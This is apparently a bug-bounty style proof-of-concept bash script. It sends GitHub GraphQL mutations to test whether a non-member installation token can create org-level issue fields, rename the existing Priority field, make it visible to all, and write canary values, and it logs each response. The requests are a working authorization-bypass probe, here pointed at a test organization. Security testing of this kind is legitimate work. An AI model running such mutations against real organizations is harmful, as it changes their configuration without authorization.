#!/bin/bash
# ESCALATION: does the non-member installation token also DEFINE and RENAME org-level
# Issue Field definitions, and write a high-entropy TEXT value it can be read back by?
API="https://api.github.com"; AUTH="Authorization: Bearer ${GH_TOKEN}"
ISSUE="I_kwDORspX2c8AAAABLRgHCQ"     # tooforg/public-test-repo#167
ORG="O_kgDOEBWenw"                    # tooforg
gq () { echo "===== GQL $1 ====="; echo "-- request:"; cat /tmp/q.json; echo; echo "-- response:";
  curl -sS -w "\nHTTP_STATUS:%{http_code}\n" -X POST "$API/graphql" -H "$AUTH" -H "Content-Type: application/json" -d @/tmp/q.json
  echo "===== END GQL $1 ====="; }
mk () { jq -nc --arg q "$1" '{query:$q}' > /tmp/q.json; }

echo "############ E0 identity + proof of no grant ############"
mk '{viewer{login}}'; gq E0
curl -sS -w "\nHTTP_STATUS:%{http_code}\n" "$API/orgs/tooforg/issue-fields" -H "$AUTH" -H "Accept: application/vnd.github+json"

echo "############ E1 createIssueField: define a NEW org-level TEXT field ############"
mk 'mutation{createIssueField(input:{ownerId:"O_kgDOEBWenw",name:"IFCANARY-CCC025A5F4C10D9E0BBE",dataType:TEXT,visibility:ORG_ONLY,description:"non-member escalation probe"}){issueField{__typename ... on IssueFieldText{id name visibility}}}}'
gq E1 | tee /tmp/e1full.txt; grep -A2 -- "-- response:" /tmp/e1full.txt | tail -n +2 | head -1 > /tmp/e1.json

echo "############ E2 updateIssueField: RENAME the org's existing Priority field ############"
mk 'mutation{updateIssueField(input:{id:"IFSS_kgDOAmmK5g",name:"IFRENAME-491E0DE2290583DE8C3C"}){issueField{__typename ... on IssueFieldSingleSelect{id name visibility}}}}'
gq E2

echo "############ E3 updateIssueField: flip Priority ORG_ONLY -> ALL ############"
mk 'mutation{updateIssueField(input:{id:"IFSS_kgDOAmmK5g",visibility:ALL}){issueField{__typename ... on IssueFieldSingleSelect{id name visibility}}}}'
gq E3

echo "############ E4 write the high-entropy TEXT canary (needs E1 to have worked) ############"
FID=$(jq -r '.data.createIssueField.issueField.id // empty' <<<"$(cat /tmp/e1.json 2>/dev/null)")
echo "resolved new field id: ${FID:-<none>}"
if [ -n "$FID" ]; then
  mk "mutation{setIssueFieldValue(input:{issueId:\"$ISSUE\",issueFields:[{fieldId:\"$FID\",textValue:\"IFVALUE-113BBC5AECEF90D4A8E5B45D\"}]}){clientMutationId}}"; gq E4
fi
echo "ALL PROBES DONE"
